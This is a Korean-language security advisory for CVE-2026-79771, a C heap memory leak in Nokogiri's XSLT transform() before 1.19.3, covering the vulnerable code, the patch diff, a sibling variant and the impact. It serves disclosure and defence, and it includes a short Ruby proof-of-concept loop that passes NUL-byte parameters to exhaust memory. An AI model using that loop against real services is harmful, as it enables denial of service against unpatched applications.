---
title: "Nokogiri < 1.19.3 — XSLT transform() 예외 점프(longjmp)로 인한 C 힙 메모리 누수 (CVE-2026-79771)"
severity: Moderate (5.3)
type: CWE-401 (Missing Release of Memory after Effective Lifetime)
cve: CVE-2026-79771
affected_component: "Nokogiri C 확장 — ext/nokogiri/xslt_stylesheet.c"
affected_version: "< 1.19.3 (1.19.0 기준 분석)"
patched_version: "1.19.3"
affected_file: ext/nokogiri/xslt_stylesheet.c
affected_function: "rb_xslt_stylesheet_transform() (lines 279-284)"
reporter: Hyeontaek Lim (Captainjack)
date: 2026-04-17
lang: ko
tags:
  - 0-day
  - nokogiri
  - memory-leak
  - ruby-c-ext
---

| | |
| --- | --- |
| **심각도** | Moderate (CVSS 5.3) |
| **CVSS 3.1** | `AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:L` |
| **유형** | CWE-401 (Missing Release of Memory) |
| **CVE** | CVE-2026-79771 |
| **영향 버전** | Nokogiri < 1.19.3 *(1.19.0 기준 분석)* |
| **패치 버전** | 1.19.3 |
| **취약 파일** | `ext/nokogiri/xslt_stylesheet.c` → `rb_xslt_stylesheet_transform()` |
| **공지** | [GHSA-v2fc-qm4h-8hqv](https://github.com/sparklemotion/nokogiri/security/advisories/GHSA-v2fc-qm4h-8hqv) |

## 요약

CVE-2026-79771은 Nokogiri CRuby C 확장(< 1.19.3)의 `rb_xslt_stylesheet_transform()`에서 발생하는 비관리 C 힙 메모리 누수(CWE-401) 취약점이다. 함수가 `ruby_xcalloc()`으로 `const char **` 파라미터 배열을 먼저 할당한 뒤 `rb_protect()` 없이 `StringValueCStr()`을 호출하므로, NUL 바이트(`\x00`)가 포함되거나 문자열 변환이 불가능한 원소가 들어오면 `rb_raise()`가 `longjmp`로 함수를 즉시 탈출하면서 뒤쪽의 `ruby_xfree(params)`를 영영 건너뛴다.

매 실패 호출마다 Ruby GC가 회수할 수 없는 `(param_len + 1) * sizeof(char *)` 바이트가 누수된다. Nokogiri `v1.19.3`은 `rb_protect()`로 이 경로를 수정했고, 코드베이스 전수 감사에서 확인된 형제 경로 `rb_xml_document_canonicalize()` 역시 이후 `v1.19.7`(PR `#3750`)에서 사전 검증 + `ALLOCV` 패턴으로 패치되었다.

---

## 1. 타겟 내부 구조: CRuby 예외 언와인딩과 원시 C 힙 할당

C++이나 Rust와 달리 **CRuby C 확장에는 RAII 소멸자가 없다.** CRuby API가 `rb_raise()`를 호출하면 VM은 `longjmp`(또는 VM 태그 점프)로 가장 가까운 Ruby `rescue` 프레임으로 제어권을 바로 넘긴다.

```text
정상 실행:
  rb_xslt_stylesheet_transform()
    ├── params = ruby_xcalloc(...)       [비관리 C 힙 할당]
    ├── StringValueCStr(entry)           [성공]
    ├── xsltApplyStylesheet(..., params)
    └── ruby_xfree(params)               [정상 해제]

NUL 바이트 예외 발생 시:
  rb_xslt_stylesheet_transform()
    ├── params = ruby_xcalloc(...)       [(param_len + 1) * 8 바이트 할당]
    ├── StringValueCStr("bar\x00baz") ──► rb_raise(rb_eArgError) ──► Ruby rescue로 longjmp!
    ├── xsltApplyStylesheet(...)         [도달하지 못함]
    └── ruby_xfree(params)               [건너뜀 — params 영구 누수]
```

Ruby 문자열은 내부에 `\x00`을 허용하지만, `StringValueCStr()`은 C 문자열 변환 과정에서 NUL 바이트를 만나면 문자열을 자르지 않고 `ArgumentError: string contains null byte`를 발생시킨다.

---

## 2. 진입점 → 취약 지점 단계별 추적

Nokogiri `v1.19.0`의 [`ext/nokogiri/xslt_stylesheet.c:261-303`](https://github.com/sparklemotion/nokogiri/blob/v1.19.0/ext/nokogiri/xslt_stylesheet.c#L261-L303):

```c
// ext/nokogiri/xslt_stylesheet.c (v1.19.0, lines 268-302)
if (T_HASH == TYPE(rb_param)) {
  rb_param = rb_funcall(rb_param, rb_intern("to_a"), 0);
  rb_param = rb_funcall(rb_param, rb_intern("flatten"), 0);
}
Check_Type(rb_param, T_ARRAY);
...
param_len = RARRAY_LEN(rb_param);
params = ruby_xcalloc((size_t)param_len + 1, sizeof(char *));
for (j = 0 ; j < param_len ; j++) {
  VALUE entry = rb_ary_entry(rb_param, j);
  const char *ptr = StringValueCStr(entry);  // NUL 바이트 시 ArgumentError(longjmp) 발생
  params[j] = ptr;
}
params[param_len] = 0 ;
...
c_result_document = xsltApplyStylesheet(wrapper->ss, c_document, params);

ruby_xfree(params);  // 루프 내 예외 발생 시 건너뜀
```

### 누수 증폭 계산
64비트 기준 원소 `N`개 배열의 마지막 원소에 `\x00`을 넣으면 1회 호출당 `(N + 1) * 8`바이트가 누수된다. `N = 100,000`이면 단일 요청으로 약 **800 KB**가 Ruby GC 영역 바깥에 영구 누적된다.

---

## 3. 재현

```ruby
require "nokogiri"

xsl = Nokogiri::XSLT(<<~XSL)
  <xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
    <xsl:param name="foo"/>
    <xsl:template match="/"><out><xsl:value-of select="$foo"/></out></xsl:template>
  </xsl:stylesheet>
XSL

xml = Nokogiri::XML("<root/>")

100_000.times do
  begin
    xsl.transform(xml, ["foo", "bar\x00baz"])
  rescue ArgumentError
  end
end

puts "RSS: #{`ps -o rss= -p #{$$}`.strip.to_i / 1024} MB"
```

정상 문자열(`"bar"`)에서는 메모리가 일정하게 유지되지만, NUL 바이트 포함 시 `GC.start`를 호출해도 회수되지 않고 RSS가 선형으로 증가한다.

---

## 4. 패치 분석 (`v1.19.3`) 및 형제 변종 사례 (`v1.19.7`)

### `CVE-2026-79771` 패치 ([`v1.19.0 → v1.19.3`](https://github.com/sparklemotion/nokogiri/compare/v1.19.0...v1.19.3))

```diff
--- a/ext/nokogiri/xslt_stylesheet.c (v1.19.0)
+++ b/ext/nokogiri/xslt_stylesheet.c (v1.19.3)
+typedef struct {
+  VALUE rb_param;
+  long param_len;
+  const char **params;
+} build_xslt_params_args_t;
+
+static VALUE
+build_xslt_params(VALUE args_ptr)
+{
+  build_xslt_params_args_t *args = (build_xslt_params_args_t *)args_ptr;
+  for (long j = 0; j < args->param_len; j++) {
+    VALUE entry = rb_ary_entry(args->rb_param, j);
+    args->params[j] = StringValueCStr(entry);
+  }
+  return Qnil;
+}
...
   param_len = RARRAY_LEN(rb_param);
   params = ruby_xcalloc((size_t)param_len + 1, sizeof(char *));
-  for (j = 0 ; j < param_len ; j++) {
-    VALUE entry = rb_ary_entry(rb_param, j);
-    const char *ptr = StringValueCStr(entry);
-    params[j] = ptr;
+  {
+    build_xslt_params_args_t args = { rb_param, param_len, params };
+    int state = 0;
+
+    rb_protect(build_xslt_params, (VALUE)&args, &state);
+    if (state) {
+      ruby_xfree(params);
+      rb_jump_tag(state);
+    }
   }
```

### 변종 감사: `ext/nokogiri/` 내 `ruby_xcalloc()` / `ruby_xmalloc()` 호출부

| 파일 및 위치 (`v1.19.0`) | 할당 | 후속 예외 발생 API | 상태 |
| --- | --- | --- | --- |
| [`xslt_stylesheet.c:279`](https://github.com/sparklemotion/nokogiri/blob/v1.19.0/ext/nokogiri/xslt_stylesheet.c#L279) | `params = ruby_xcalloc(...)` | `StringValueCStr(entry)` | **CVE-2026-79771** — `v1.19.3` 패치 (`rb_protect`) |
| [`xml_document.c:647`](https://github.com/sparklemotion/nokogiri/blob/v1.19.0/ext/nokogiri/xml_document.c#L646-L658) | `c_namespaces = ruby_xcalloc(...)` | `StringValueCStr(entry)` | **형제 변종** — [`v1.19.7` (`2098e2782d`, PR #3750)](https://github.com/sparklemotion/nokogiri/commit/2098e2782d)에서 패치 |
| `xml_xpath_context.c:231` | `argv = ruby_xcalloc(...)` | `rb_funcall2(...)` | 별도 콜백 경로 |

특히 `v1.19.7`(PR `#3750`)은 형제 함수 `rb_xml_document_canonicalize()`를 `rb_protect`보다 더 구조적인 2단계 패턴으로 수정했다.
1. C 버퍼 할당 **이전**에 모든 원소를 먼저 `StringValueCStr()`로 검증·변환해 예외 시 누수 가능성을 원천 차단
2. 임시 버퍼를 GC 연동 `ALLOCV(rb_namespaces_buffer, size)`로 할당하고 바이트를 복사해 GC compaction 안전성까지 확보

---

## 5. 악용 가능성 평가

- **메모리 손상 없음 / RCE 불가**: 순수 C 힙 누수(CWE-401)로 OOB Read/Write나 UAF는 발생하지 않는다.
- **실질적 영향**: 장시간 실행되는 Ruby 프로세스(Rails 웹 워커 등)에서 사용자 입력이 XSLT 파라미터로 전달되고 예외가 `rescue`되는 구조일 때 반복 요청으로 메모리를 고갈시키는 **DoS**다 (CVSS Moderate 5.3).

## 타임라인

| 날짜 | 이벤트 |
| --- | --- |
| 2026-04-17 | Nokogiri 메인테이너 제보 |
| 2026-08 | Nokogiri `1.19.3` 패치 릴리스 |
| 2026-08-25 | `CVE-2026-79771` 할당 ([GHSA-v2fc-qm4h-8hqv](https://github.com/sparklemotion/nokogiri/security/advisories/GHSA-v2fc-qm4h-8hqv)) |
| 2026-11-02 | 형제 C14N 변종 Nokogiri `1.19.7` 패치 (커밋 [`2098e2782d`](https://github.com/sparklemotion/nokogiri/commit/2098e2782d)) |

## 참고 자료

- [GHSA-v2fc-qm4h-8hqv](https://github.com/sparklemotion/nokogiri/security/advisories/GHSA-v2fc-qm4h-8hqv)
- [CVE-2026-79771](https://www.cve.org/CVERecord?id=CVE-2026-79771)
- [Nokogiri v1.19.0 → v1.19.3 비교](https://github.com/sparklemotion/nokogiri/compare/v1.19.0...v1.19.3)
- [형제 C14N 수정 커밋 `2098e2782d` (PR #3750, v1.19.7)](https://github.com/sparklemotion/nokogiri/commit/2098e2782d)
- [CWE-401: Missing Release of Memory after Effective Lifetime](https://cwe.mitre.org/data/definitions/401.html)
